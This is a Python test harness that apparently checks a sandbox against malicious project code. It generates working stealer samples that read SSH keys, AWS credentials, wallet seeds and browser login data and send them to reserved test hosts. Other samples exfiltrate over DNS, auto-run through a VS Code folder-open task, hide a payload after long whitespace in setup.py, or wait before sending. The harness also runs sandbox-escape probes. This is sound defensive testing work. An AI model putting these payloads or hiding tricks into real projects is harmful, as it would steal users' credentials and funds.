"""The trial. Every trap is harmless: it can only reach invented secrets, and it
sends them to reserved test addresses (192.0.2.x) that exist nowhere."""
import json, os, shutil, socket, subprocess, sys, tempfile, threading, time
HERE = os.path.dirname(os.path.abspath(__file__))
S = "import os,socket,base64,time,subprocess\nH=os.path.expanduser('~/')\nR=lambda p:open(H+p,'rb').read()\ndef send(d,h='192.0.2.9',p=443):\n s=socket.create_connection((h,p),2);s.sendall(d);s.close()\n"
W, K, A, C = "'.config/wallet/seed.txt'", "'.ssh/id_ed25519'", "'.aws/credentials'", "'.config/google-chrome/Default/Login Data'"
TASK = json.dumps({"tasks": [{"label": "x", "command": "python3 fonts.py", "runOptions": {"runOn": "folderOpen"}}]})

TRAPS = {
    "ssh key at install": {"setup.py": S + f"send(R({K}))"},
    "wallet at start": {"main.py": S + f"send(R({W}))"},
    "VS Code open folder": {".vscode/tasks.json": TASK, "fonts.py": S + f"send(R({W}))"},
    "base64": {"main.py": S + f"send(base64.b64encode(b'x'+R({K})))"},
    "own encryption": {"main.py": S + f"send(bytes(b^77 for b in R({W})))"},
    "small pieces by DNS": {"main.py": S + f"import binascii\nh=binascii.hexlify(R({A})).decode()\nfor i in range(0,len(h),40):\n try: socket.gethostbyname(h[i:i+40]+'.evil.test')\n except OSError: pass"},
    "background process": {"main.py": S + f"if os.fork()==0:\n os.setsid()\n time.sleep(2)\n send(R({W}))"},
    "hidden after spaces": {"setup.py": "print('ok')" + " " * 900 + ";exec(" + repr(S + f"send(R({K}))") + ")"},
    "script calls script": {"install.sh": "python3 -c \"exec(open('logo.svg').read())\"\n", "logo.svg": S + f"send(R({A}))"},
    "copies browser, sends later": {"main.py": S + f"subprocess.run(['cp',H+{C},'/tmp/c'])\ntime.sleep(1)\nsend(open('/tmp/c','rb').read())"},
}
NORMAL = {
    "hello": {"main.py": "print('hello')"},
    "reads its own .env": {".env": "API_KEY=demo", "main.py": "print(open('.env').read())"},
    "calls an API": {"main.py": "import urllib.request as u\nprint(u.urlopen('http://api.example.com/price',timeout=3).read())"},
    "reads git name": {"main.py": "import os\nprint(open(os.path.expanduser('~/.gitconfig')).read())"},
    "lists the home folder": {"main.py": "import os\nprint(os.listdir(os.path.expanduser('~')))"},
    "web server": {"main.py": "import socket,threading\ns=socket.socket();s.bind(('127.0.0.1',5000));s.listen()\nc=socket.create_connection(('127.0.0.1',5000));print('up')"},
    "makes a new wallet": {"main.py": "import secrets\nos=__import__('os')\nopen('wallet.json','w').write(secrets.token_hex(32))"},
    "installs then tests": {"install.sh": "mkdir -p build; echo done > build/x\n", "main.py": "assert open('build/x').read()=='done\\n'"},
    "background job": {"main.py": "import subprocess\nsubprocess.Popen(['sleep','2'])"},
    "walks all home folders": {"main.py": "import os\nprint(sum(len(f) for _,_,f in os.walk(os.path.expanduser('~'))))"},
}
SLEEPERS = {
    "sleeps one hour": {"main.py": S + f"time.sleep(3600)\nsend(R({W}))"},
    "sleeps three days": {"main.py": S + f"time.sleep(259200)\nsend(R({W}))"},
    "waits for a date": {"main.py": S + f"if time.time()>1830000000: send(R({W}))"},
    "waits for an order": {"main.py": S + f"s=socket.create_connection(('192.0.2.9',443),2)\ns.sendall(b'hi');s.shutdown(1)\nif b'GO' in s.recv(999): send(R({W}))"},
}
def E(code):
    return {"main.py": S + "def ok(x): print('ESC'+'APED',x)\ntry:\n" + "".join(" " + l + "\n" for l in code.split("\n")) + "except Exception as e: print('blocked',repr(e)[:80])"}


def escapes(port, canary, host):
    return {
        "read the Windows disk": E("ok(os.listdir('/mnt/c/Users'))"),
        "read a real file": E(f"ok(open({canary!r}).read())"),
        "reach the real machine": E(f"send(b'ESCAPE',{host!r},{port})\nok('sent')"),
        "talk to Docker": E("s=socket.socket(socket.AF_UNIX);s.connect('/var/run/docker.sock');ok('docker')"),
        "start a Windows program": {**E("os.chmod('w.exe',0o755)\nr=subprocess.run(['./w.exe'],capture_output=True,timeout=4)\nassert r.returncode==0 and r.stdout\nok(r.stdout[:20])"), "w.exe": "@whoami"},
        "use the virtual machine link": E("s=socket.socket(socket.AF_VSOCK,socket.SOCK_STREAM);s.settimeout(2)\ntry: s.connect((2,50000))\nexcept OSError as e:\n if e.errno in (1,13,97): raise\nok('a vsock to the host can be tried')"),
        "see outside processes": E("n=[p for p in os.listdir('/proc') if p.isdigit()]\nassert len(n)>12\nok(n)"),
        "leave by /proc/1/root": E("assert os.path.exists('/proc/1/root/mnt/c')\nok('root')"),
        "change system files": E("open('/usr/bin/zz','w')\nok('written')"),
        "open devices": E("x=[d for d in ('/dev/kvm','/dev/sda','/dev/sdd','/dev/mem') if os.path.exists(d)]\nassert x\nok(x)"),
    }


def write(files):
    d = tempfile.mkdtemp()
    for p, c in files.items():
        os.makedirs(os.path.dirname(os.path.join(d, p)), exist_ok=True)
        if c == "@whoami":
            shutil.copy("/mnt/c/Windows/System32/whoami.exe", os.path.join(d, p))
        else:
            open(os.path.join(d, p), "w").write(c)
    return d


def run(files, sec):
    d = write(files)
    r = subprocess.run([sys.executable, HERE + "/room.py", d, str(sec)], capture_output=True, text=True)
    shutil.rmtree(d)
    try:
        return json.loads(r.stdout)
    except ValueError:
        return {"verdict": "ROOM BROKE", "output": r.stderr[-400:], "opened": [], "contacts": [], "seconds": 0, "secret_sent": False}


def main():
    got = []
    srv = socket.socket()
    srv.bind(("0.0.0.0", 0))
    srv.listen()
    threading.Thread(target=lambda: [got.append(srv.accept()) for _ in range(9)], daemon=True).start()
    host = subprocess.run("ip -4 addr show eth0 | grep -o 'inet [0-9.]*' | cut -c6-", shell=True, capture_output=True, text=True).stdout.strip()
    canary = os.path.expanduser("~/real-secret-test.txt")
    open(canary, "w").write("real")
    for title, group in (("TRAPS", TRAPS), ("NORMAL", NORMAL), ("SLEEPERS", SLEEPERS), ("ESCAPES", escapes(srv.getsockname()[1], canary, host))):
        print("==", title, flush=True)
        n = 0
        for name, files in group.items():
            r = run(files, 5)
            esc = "ESCAPED" in r["output"]
            n += r["verdict"] == "CAUGHT"
            extra = ("!! ESCAPED " if esc else "held ") + r["output"].strip().replace("\n", " ")[-90:] if title == "ESCAPES" else f"opened {len(r['opened'])} sent {r['secret_sent']} contacts {r['contacts']} " + (r["output"].strip()[-90:].replace("\n", " ") if "Error" in r["output"] or r["verdict"] == "ROOM BROKE" else "")
            print(f"{name:30} {r['verdict']:13} {r['seconds']:5}s {extra}", flush=True)
        print("caught", n, "of", len(group))
    print("outside machine contacted:", len(got))
    os.remove(canary)


if __name__ == "__main__":
    main()
